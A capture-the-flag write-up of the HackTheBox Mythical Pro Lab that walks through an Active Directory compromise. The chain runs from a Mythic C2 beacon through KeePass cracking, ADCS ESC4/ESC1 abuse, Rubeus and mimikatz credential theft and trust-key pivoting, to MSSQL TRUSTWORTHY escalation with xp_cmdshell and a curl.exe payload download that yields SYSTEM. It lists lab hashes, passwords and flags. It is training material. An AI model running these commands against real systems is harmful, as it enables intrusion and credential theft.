---
title: "HackTheBox — Mythical Pro Lab"
machine: "Mythical"
platform: "HackTheBox Pro Lab"
difficulty: "Medium"
os: "Windows Server 2022 / Active Directory"
date: 2026-12-16
tags: ["prolab", "red-team-operator", "active-directory", "mythic", "c2", "adcs", "esc4", "esc1", "mssql", "kerberos", "trust", "wdigest"]
summary: "Red Team Operator I Pro Lab: starting from an internal Mythic C2 with a live Apollo beacon on DC01, a cwRsync KeePass vault leads to ADCS ESC4→ESC1 and Administrator, the trust key pivots into MYTHICAL-EU, MSSQL msdb TRUSTWORTHY gives a DC02 beacon, and the final flag is root's Wdigest cleartext in LSASS."
---

## Overview / TL;DR

You start with an operator login to the internal **Mythic C2** and a live **Apollo beacon** as
`MYTHICAL-US\Momo.Ayase` on the domain controller **DC01**. From there:

```
Mythic C2 (10.13.38.32:7443) → Apollo beacon as Momo.Ayase @ DC01
  → C:\_admin\cwrsync\bin: flag.txt (flag #1) + it.kdbx (KeePass, pw 741852) → domjoin creds
  → ADCS ESC4 (Machine template) → ESC1 (SAN + SID) → cert as Administrator
  → Rubeus asktgt /getcredentials → Administrator NTLM → Invoke-SMBExec → SYSTEM on DC01
  → C:\Users\Administrator\Desktop\flag.txt (flag #2)
  → lsadump::trust /patch → trust key → cross-domain TGT (mythical-us$ @ mythical-eu.vl)
  → \\dc02\dev\getusers.exe → svc_ldap = svc_sql password
  → MSSQL msdb TRUSTWORTHY (EXECUTE AS OWNER) → sysadmin → xp_cmdshell → callback on DC02
  → SeImpersonate → PrintSpoofer64 → SYSTEM on DC02 → LSASS WDigest root cleartext (flag #3)
```

## 1. Recon & C2 foothold

- The visible perimeter of the Mythical network is tiny: `10.13.38.32` (Mythic C2, 7443) and
  `10.13.38.33` (Ubuntu — vsftpd anonymous FTP with `sliver-client_linux` + `red_127.0.0.1.cfg`,
  SSH, 8443 TLS). DC01 (`10.13.38.31`) is not reachable directly from the VPN — it is reached
  **through the beacon** (internal IPs `192.168.25.2` / `192.168.1.10`).
- **Mythic API** (CLI-first — no GUI needed):

```bash
curl -sk -X POST https://10.13.38.32:7443/auth \
  -H 'Content-Type: application/json' \
  -d '{"username":"mythic_admin","password":"<lab password>"}'     # → access_token (JWT)
# GraphQL: POST https://10.13.38.32:7443/graphql/  (trailing slash!)  Authorization: Bearer <JWT>
```

- 18 callbacks in the operation; **five healthy Apollo beacons** (display ids 14–18) checking in
  live as `MYTHICAL-US\Momo.Ayase` on **Windows Server 2022 Datacenter** (host `DC01`).
- **Ops gotcha that cost us time:** GraphQL responses larger than ~1 KB stall over the VPN path
  (MTU blackhole). Sending `Accept-Encoding: gzip` (and decompressing) fixes every query.
- Tasking + output: `createTask(callback_id, command:"shell", params:"whoami")` →
  `task_by_pk` / `response` tables. Task output returned:
  `mythical-us\momo.ayase`, `dc01`, `192.168.25.2` / `192.168.1.10`.

<img src="/writeups/mythical/01-mythic-callbacks.png" alt="Mythic callbacks" loading="lazy" />
<img src="/writeups/mythical/02-dc01-exec.png" alt="DC01 exec" loading="lazy" />

## 2. Flag #1 and the KeePass vault

- Poking at `C:\_admin\cwrsync\bin` on DC01 (cwRsync was installed there) immediately yielded
  **`flag.txt`** → **flag #1 = `MYTH{306e2c1b5690892f21b5d86ea4bbdbc3}`**.
- The same directory held **`it.kdbx`** (1,605 B, KeePass **KDBX4**). It was exfiltrated in
  400-character base64 chunks through the beacon (large task responses stall even gzipped).
- `keepass2john` does not handle KDBX4; a small parallel `pykeepass` brute
  (`scripts/kdbx_brute.py`, rockyou top-3k, 9 processes) cracked it in ~2.5 minutes:
  **password `741852`**.
- Vault entry: **`MYTHICAL-US\domjoin : hKvhexY5BtAgtWAY`** — the domain-join account.

<img src="/writeups/mythical/04-kdbx-crack-domjoin.png" alt="KeePass crack" loading="lazy" />
<img src="/writeups/mythical/03-flag1.png" alt="Flag 1" loading="lazy" />

## 3. ADCS: ESC4 → ESC1 → Administrator on MYTHICAL-US

Certify (v2.0.0 — verbs are `enum-templates` / `request`, not the old `find`) flagged the
**Machine** template as **ESC4**: `Domain Computers` hold `WriteProperty`, `WriteDacl`,
`WriteOwner` over it. As `domjoin` (default `MachineAccountQuota`):

1. **Create a machine account** with StandIn:
   `StandIn --computer MYTHIC01 --make` → `MYTHIC01$ : LHt5lYqsYgI12xs`.
2. As `MYTHIC01$`, rewrite the Machine template into **ESC1**: enable the SAN extension (ESS)
   and grant enrollment to Domain Users:
   `StandIn --ADCS --filter Machine --ess --add`
   `StandIn --ADCS --filter Machine --ntaccount "mythical-us\domain users" --enroll --add`.
3. **Request a certificate as Administrator.** Delta: `Administrator` has no
   `userPrincipalName`, so a UPN-style request failed with `KRB-ERROR 66`. Requesting with the
   **SID extension** (`--sid S-1-5-21-…-500`) instead produced `cert2.pfx`.
4. `Rubeus asktgt /user:Administrator /certificate:cert2.pfx /nowrap /getcredentials` →
   TGT + **Administrator NTLM `C583EF48C5ED66C727AECB6FAB87AC12`**.

<img src="/writeups/mythical/05-adcs-esc4-esc1-admin.png" alt="ADCS ESC4→ESC1" loading="lazy" />

## 4. SYSTEM on DC01 → flag #2

- `Rubeus asktgt /ptt` loaded the Administrator TGT into a callback's logon session (admin SMB to
  `\\dc01\c$` confirmed). `sc`/`schtasks` remote were denied and CIM WMI returned 8, so
  **`Invoke-SMBExec.ps1`** with the NTLM hash was used, running the existing agent copy
  (`C:\ProgramData\Google\update.exe`) — a watchdog keeps several copies alive.
- **New callback display_id 19: `SYSTEM`, pid 7696, integrity level 4** on DC01.
- Flag hunt as SYSTEM: `C:\Users\Administrator\Desktop\flag.txt` →
  **flag #2 = `MYTH{76cf35201cef0f28026e5bc18e9caa87}`**.

<img src="/writeups/mythical/06-system-dc01.png" alt="SYSTEM on DC01" loading="lazy" />

## 5. Trust key → MYTHICAL-EU

- Real `mimikatz.exe` on cb19: `lsadump::trust /patch` → **MYTHICAL-EU → MYTHICAL-US trust key
  rc4_hmac_nt `67844cc3d12ea7c003823e6ca1ff5bc5`** (plus AES keys). Offline LSA secrets from the
  SECURITY hive also exposed `DefaultPassword = HelloTurboGranny25` (a red herring for the path).
- Cross-domain TGT: `Rubeus asktgt /user:mythical-us$ /domain:mythical-eu.vl /rc4:67844… /ptt`.
  With that ticket: `\\dc02.mythical-eu.vl\dev` is readable → `getusers.exe` (and
  `Autologon64.exe`). `strings getusers.exe` → **`MYTHICAL-EU\svc_ldap : osaRXWkDf2y5SGh5`** —
  and the same password works for **`svc_sql`**.

<img src="/writeups/mythical/07-trust-key.png" alt="Trust key" loading="lazy" />

## 6. MSSQL on DC02 → callback → SYSTEM → final flag

- SQL auth failed, and integrated auth from DC01 failed with *untrusted domain* (one-way trust).
  Fix: `LogonUser(LOGON32_LOGON_NEW_CREDENTIALS)` (net-only) + impersonation in PowerShell →
  Windows login as `MYTHICAL-EU\svc_sql` → MSSQL `dc02:1433` OK.
- `svc_sql` is not sysadmin, but owns **`msdb`**, which is **TRUSTWORTHY**:

```sql
CREATE PROCEDURE sp_privesc WITH EXECUTE AS OWNER AS
  EXEC sp_addsrvrolemember 'MYTHICAL-EU\svc_sql','sysadmin';
EXEC sp_privesc;
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
```

- `xp_cmdshell` → whoami = `nt service\mssql$sqlexpress`. DC02 couldn't read DC01 SYSVOL (trust
  is one-way), so the agent payload was pulled straight from Mythic with
  `curl.exe -k https://192.168.1.100:7443/direct/download/<uuid>` → `C:\ProgramData\update.exe`
  → **callback display_id 20: host DC02, user `MSSQL$SQLEXPRESS`** (High IL, `SeImpersonate`
  enabled, WinDefend stopped).
- `PrintSpoofer64.exe -c C:\ProgramData\update.exe` → **SYSTEM callback 21 (`DC02$`, pid 5972,
  integrity 4)**.
- `mimikatz sekurlsa::logonpasswords` → **`MYTHICAL-EU\root` WDigest cleartext**:

🏁 **flag #3 (final) = `MYTH{5ce966ce482c67269934e0d01c169b20}`** (NTLM `4c2b84c751184336dff2c410d116cf42`)

<img src="/writeups/mythical/08-eu-mssql-dc02-callback.png" alt="EU pivot → MSSQL → DC02" loading="lazy" />
<img src="/writeups/mythical/09-system-dc02-final-flag.png" alt="SYSTEM DC02 → final flag" loading="lazy" />

## Flags

| # | Flag | Where |
|---|------|-------|
| 1 | `MYTH{306e2c1b5690892f21b5d86ea4bbdbc3}` | DC01 `C:\_admin\cwrsync\bin\flag.txt` (as Momo.Ayase) |
| 2 | `MYTH{76cf35201cef0f28026e5bc18e9caa87}` | DC01 `C:\Users\Administrator\Desktop\flag.txt` (as SYSTEM) |
| 3 | `MYTH{5ce966ce482c67269934e0d01c169b20}` | DC02 LSASS — `MYTHICAL-EU\root` WDigest cleartext |

## Credentials & artifacts

| Principal | Secret | Use |
| --- | --- | --- |
| `mythic_admin` | lab password → JWT (`loot/mythic-token.txt`) | Mythic API |
| `MYTHICAL-US\domjoin` | `hKvhexY5BtAgtWAY` (it.kdbx, pw `741852`) | machine-account creation, ESC4 writer |
| `MYTHICAL-US\MYTHIC01$` | `LHt5lYqsYgI12xs` | template edit (ESC1) |
| `MYTHICAL-US\Administrator` | NTLM `C583EF48C5ED66C727AECB6FAB87AC12` (`loot/cert2.pfx`) | SMBExec → SYSTEM DC01 |
| trust key EU→US | rc4 `67844cc3d12ea7c003823e6ca1ff5bc5` | cross-domain TGT |
| `MYTHICAL-EU\svc_ldap` / `svc_sql` | `osaRXWkDf2y5SGh5` | LDAP / MSSQL |
| `MYTHICAL-EU\root` | `MYTH{5ce966ce…}` (WDigest) | final flag |

Scripts: `scripts/mx.py` + `scripts/mythic.py` (Mythic GraphQL tasking/output), `exfil2.py`
(chunked exfil), `kdbx_brute.py`, `term-shot.mjs` (screenshot renderer), `cdp-*.mjs`.
Everything is in `loot/credentials.md` and the timeline in `NOTES.md`.

*Lab notes: this instance's `.33` was the Ubuntu Sliver C2 box (Puppet's entry), not DC02 — the
real DC02 lives inside the beacon network. Certify was v2.0.0. All flags are the lab's own.*
